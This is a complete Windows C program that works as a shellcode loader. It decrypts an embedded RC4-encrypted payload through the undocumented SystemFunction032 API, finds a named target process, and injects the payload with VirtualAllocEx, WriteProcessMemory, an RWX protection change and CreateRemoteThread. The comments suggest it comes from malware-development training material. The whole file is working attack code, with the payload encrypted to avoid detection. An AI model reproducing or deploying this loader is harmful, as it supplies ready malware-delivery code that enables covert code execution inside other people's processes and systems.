#include <Windows.h>
#include <stdio.h>
#include <winternl.h>

// this is what SystemFunction032 function take as a parameter
typedef struct
{
	DWORD   Length;
	DWORD   MaximumLength;
	PVOID   Buffer;

} USTRING;

// defining how does the function look - more on this structure in the api hashing part
typedef NTSTATUS(NTAPI* fnSystemFunction032)(
	struct USTRING* Img,
	struct USTRING* Key
	);

BOOL Rc4EncryptionViSystemFunc032(IN PBYTE pRc4Key, IN PBYTE pPayloadData, IN DWORD dwRc4KeySize, IN DWORD sPayloadSize) {

	// the return of SystemFunction032
	NTSTATUS        STATUS = NULL;

	// making 2 USTRING variables, 1 passed as key and one passed as the block of data to encrypt/decrypt
	USTRING         Key = { .Buffer = pRc4Key,              .Length = dwRc4KeySize,         .MaximumLength = dwRc4KeySize },
		Img = { .Buffer = pPayloadData,         .Length = sPayloadSize,         .MaximumLength = sPayloadSize };


	// since SystemFunction032 is exported from Advapi32.dll, we load it Advapi32 into the prcess,
	// and using its return as the hModule parameter in GetProcAddress
	fnSystemFunction032 SystemFunction032 = (fnSystemFunction032)GetProcAddress(LoadLibraryA("Advapi32"), "SystemFunction032");

	// if SystemFunction032 calls failed it will return non zero value
	if ((STATUS = SystemFunction032(&Img, &Key)) != 0x0) {
		printf("[!] SystemFunction032 FAILED With Error : 0x%0.8X\n", STATUS);
		return FALSE;
	}

	return TRUE;
}

unsigned char Rc4CipherText[] = {
		0xE9, 0xF6, 0x1D, 0x61, 0x3F, 0x33, 0x1D, 0x76, 0xF1, 0x62, 0xCA, 0x97, 0x6A, 0x25, 0xD3, 0xCF,
		0xC3, 0x9D, 0x3B, 0xA9, 0xD2, 0xD2, 0x3C, 0x6B, 0xE5, 0x25, 0xB7, 0xE9, 0xDE, 0xBD, 0x1C, 0xDB,
		0xD0, 0x50, 0x0B, 0x86, 0xE1, 0x29, 0x98, 0xBF, 0x8B, 0xB6, 0xAC, 0xEF, 0xDF, 0x0B, 0xB8, 0x9B,
		0xA9, 0x5F, 0xBF, 0x5E, 0xB7, 0xEE, 0xF7, 0x53, 0x3B, 0x7D, 0x85, 0xBB, 0x82, 0x72, 0x0D, 0x90,
		0xAE, 0x51, 0xE2, 0x4A, 0xED, 0x7F, 0xD8, 0x59, 0x6E, 0x35, 0x54, 0xBC, 0xCD, 0x21, 0x32, 0x38,
		0xA0, 0x0E, 0xDA, 0xB1, 0xE3, 0x21, 0x5D, 0x1D, 0xE9, 0x7E, 0x8F, 0x77, 0x03, 0x32, 0xB7, 0x27,
		0x9A, 0x78, 0xF0, 0x94, 0x7B, 0xCA, 0xEB, 0x28, 0x85, 0x22, 0x36, 0x70, 0x97, 0xAD, 0xAB, 0xB7,
		0x87, 0xF6, 0x21, 0xD5, 0x24, 0x56, 0x3C, 0xA0, 0xE4, 0x95, 0x8B, 0x08, 0x5D, 0xBC, 0x89, 0x3C,
		0xE3, 0xED, 0x35, 0xD2, 0xBC, 0xBB, 0xFE, 0x88, 0x4F, 0xAD, 0x3A, 0xE9, 0xF6, 0x3C, 0x8F, 0x0E,
		0x50, 0xFE, 0x62, 0x74, 0x03, 0x81, 0x9F, 0xEE, 0xF7, 0x12, 0x46, 0x3E, 0x2B, 0xE9, 0x07, 0xA8,
		0x0E, 0x34, 0x49, 0x36, 0x84, 0x25, 0xA6, 0x69, 0x37, 0x68, 0x1E, 0x14, 0xFB, 0xD0, 0x14, 0x17,
		0x28, 0x6F, 0x6A, 0x60, 0x87, 0xED, 0xA1, 0xA0, 0xFD, 0x54, 0xEC, 0x21, 0x58, 0x9E, 0x71, 0x04,
		0xEF, 0x73, 0xE9, 0x55, 0x82, 0x15, 0x7D, 0x86, 0x66, 0x27, 0xBF, 0xE8, 0x9F, 0x2E, 0xE3, 0x1C,
		0xE1, 0xD3, 0x2F, 0x87, 0x88, 0x1D, 0xCF, 0xDA, 0xC7, 0xC3, 0x83, 0x4E, 0x59, 0x7A, 0xF7, 0x6A,
		0xE6, 0x30, 0x1B, 0x49, 0x79, 0x39, 0x9D, 0xE6, 0x43, 0x20, 0x38, 0x28, 0x52, 0x0A, 0x88, 0x15,
		0x83, 0x49, 0xDA, 0x45, 0x1D, 0x67, 0x2C, 0x44, 0x2B, 0x5C, 0xFA, 0xD6, 0xDF, 0xE9, 0x4D, 0x4F,
		0x54, 0x08, 0x1D, 0x25, 0xAC, 0x8B, 0xA2, 0xDE, 0x80, 0xA7, 0xE9, 0x12, 0xAA, 0xCB, 0x30, 0x38 };


unsigned char Rc4Key[] = {
		0x00, 0x40, 0xDD, 0xDA, 0x96, 0xBC, 0xEE, 0x58, 0x4A, 0x54, 0x3E, 0x59, 0xB1, 0x20, 0x1A, 0x47 };


// Struct for Function Pointer NtQuerySystemInformation
typedef NTSTATUS(NTAPI* fnNtQuerySystemInformation)(
	SYSTEM_INFORMATION_CLASS SystemInformationClass,
	PVOID                    SystemInformation,
	ULONG                    SystemInformationLength,
	PULONG                   ReturnLength
	);


BOOL GetRemoteProcess(LPCWSTR ProcName, DWORD* pPID, HANDLE* phProcess) {


	fnNtQuerySystemInformation			 pNtQuerySystemInformation = NULL;
	
	ULONG						 	     uReturn1 = NULL,
										 uReturn2 = NULL;

	PSYSTEM_PROCESS_INFORMATION	 SystemProcInfo = NULL;

	NTSTATUS							 STATUS = NULL;
	
	PVOID								 pValueToFREE = NULL;



	// Base Address to NtQuerySystemInformation
	pNtQuerySystemInformation = (fnNtQuerySystemInformation)GetProcAddress(GetModuleHandleA("NTDLL.DLL"), "NtQuerySystemInformation");
	if (pNtQuerySystemInformation == NULL) {
		printf("Error NtQuerySystemInformation: %d \n", GetLastError());
		return FALSE;
	}

	// Get Size to Array SystemProcessInformation
	pNtQuerySystemInformation(SystemProcessInformation, NULL, NULL, &uReturn1);
	

	// Allocate Memory for SYSTEM_PROCESS_INFORMATION
	SystemProcInfo = (PSYSTEM_PROCESS_INFORMATION)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, (SIZE_T)uReturn1);
	if (SystemProcInfo == NULL) {
		printf("HeapAlloc Failed: %d \n", GetLastError());
		return FALSE;
	}

	
	// Save its initial value before the while loop to free it later
	pValueToFREE = SystemProcInfo;


	// Fill SystemProcInfo buffer with all running processes information
	STATUS = pNtQuerySystemInformation(SystemProcessInformation, SystemProcInfo, uReturn1, &uReturn2);
	if (STATUS != 0x0) {
		printf("Error status: 0x%0.8X \n", STATUS);
		return FALSE;
	}

	while (TRUE) {

		// Check The Process Name size and comparing the enumerated process name to the intended target process
		if (SystemProcInfo->ImageName.Length && wcscmp(SystemProcInfo->ImageName.Buffer, ProcName) == 0) {

			// if match, saved PID and Handle to the process.
			*pPID = (DWORD)SystemProcInfo->UniqueProcessId;
			*phProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, (DWORD)SystemProcInfo->UniqueProcessId);
			break;
		}

		// if NextEntryOffSet is 0, We have reached the last element of the array
		if (!SystemProcInfo->NextEntryOffset)
			break;


		// Move to the next element in array
		SystemProcInfo = (PSYSTEM_PROCESS_INFORMATION)((ULONG_PTR)SystemProcInfo + SystemProcInfo->NextEntryOffset);
	}

	// Free using initial Address
	HeapFree(GetProcessHeap(), 0, pValueToFREE);

	// Check if we successfully got the target process handle
	if (*pPID == NULL || *phProcess == NULL)
		return FALSE;
	else
		return TRUE;

}



BOOL ProcessInject(IN PBYTE DecryptShellcode, SIZE_T sizeDecrypt, HANDLE* hProcess) {
	LPVOID Memory = NULL;
	DWORD oldProtect = NULL;
	SIZE_T bytes = NULL;
	HANDLE hThread = NULL;


	// Allocate Memory for Process target
	Memory = VirtualAllocEx(*hProcess, NULL, sizeDecrypt, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	if (Memory == NULL) {
		printf("Error VitrualAllocEx: %d \n", GetLastError());
		return FALSE;
	}


	// Write Shellcode in memory to Process target
	if (!WriteProcessMemory(*hProcess, Memory, DecryptShellcode, sizeDecrypt, &bytes)) {
		printf("Error Writting Memory into Process: %d \n", GetLastError());
		return FALSE;
	}


	// Change Protect Memory PAGE_READWRITE to PAGE_EXECUTE_READWRITE
	if (!VirtualProtectEx(*hProcess, Memory, sizeDecrypt, PAGE_EXECUTE_READWRITE, &oldProtect)) {
		printf("Error VirtualProtectEx: %d \n", GetLastError());
		return FALSE;
	}

	// Create Thread for Execution Shellcode.
	hThread = CreateRemoteThread(*hProcess, NULL, NULL, Memory, NULL, NULL, NULL);
	if (hThread == NULL) {
		printf("Error CreateRemote Thread: %d \n", GetLastError());
		return FALSE;
	}

	WaitForSingleObject(hThread, INFINITE);
	CloseHandle(hThread);
	VirtualFreeEx(*hProcess, Memory, 0, MEM_RELEASE);
	return TRUE;
}



int wmain(int argc, wchar_t * argv[]) {

	DWORD pPID = NULL;
	HANDLE hPROCESS = NULL;

	if (argc < 2) {
		printf("Usage .\Binary.exe <ProcessName>");
		return -1;
	}

	if (!GetRemoteProcess(argv[1], &pPID, &hPROCESS)) {
		printf("Error GetRemoteProcess");
		return -1;
	}

	printf("[+] PID: %d \n", pPID);
	printf("[+] Handle: 0x%p \n", hPROCESS);
	printf("[+] PRESS ENTER TO DECRYPT SHELLCODE... \n");
	getchar();


	if (!Rc4EncryptionViSystemFunc032(Rc4Key, Rc4CipherText, sizeof(Rc4Key), sizeof(Rc4CipherText))) {
		printf("Error to decrypt");
		return -1;
	}

	printf("[+] SHELLCODE DESENCRYPTED ... \n");
	printf("[+] PRESS ENTER TO INJECT SHELLCODE DESENCRYPTED INTO PROCESS FOUND... \n");
	getchar();

	if (!ProcessInject(Rc4CipherText, sizeof(Rc4CipherText), &hPROCESS)) {
		printf("Error PROCESS INJECT");
		return -1;
	}

	printf("[*] DONE, SHELLCODE INJECT INTO PROCESS [*] \n");
	printf("[+] PRESS ENTER TO QUIT... \n");
	getchar();

	CloseHandle(hPROCESS);
	return 0;

}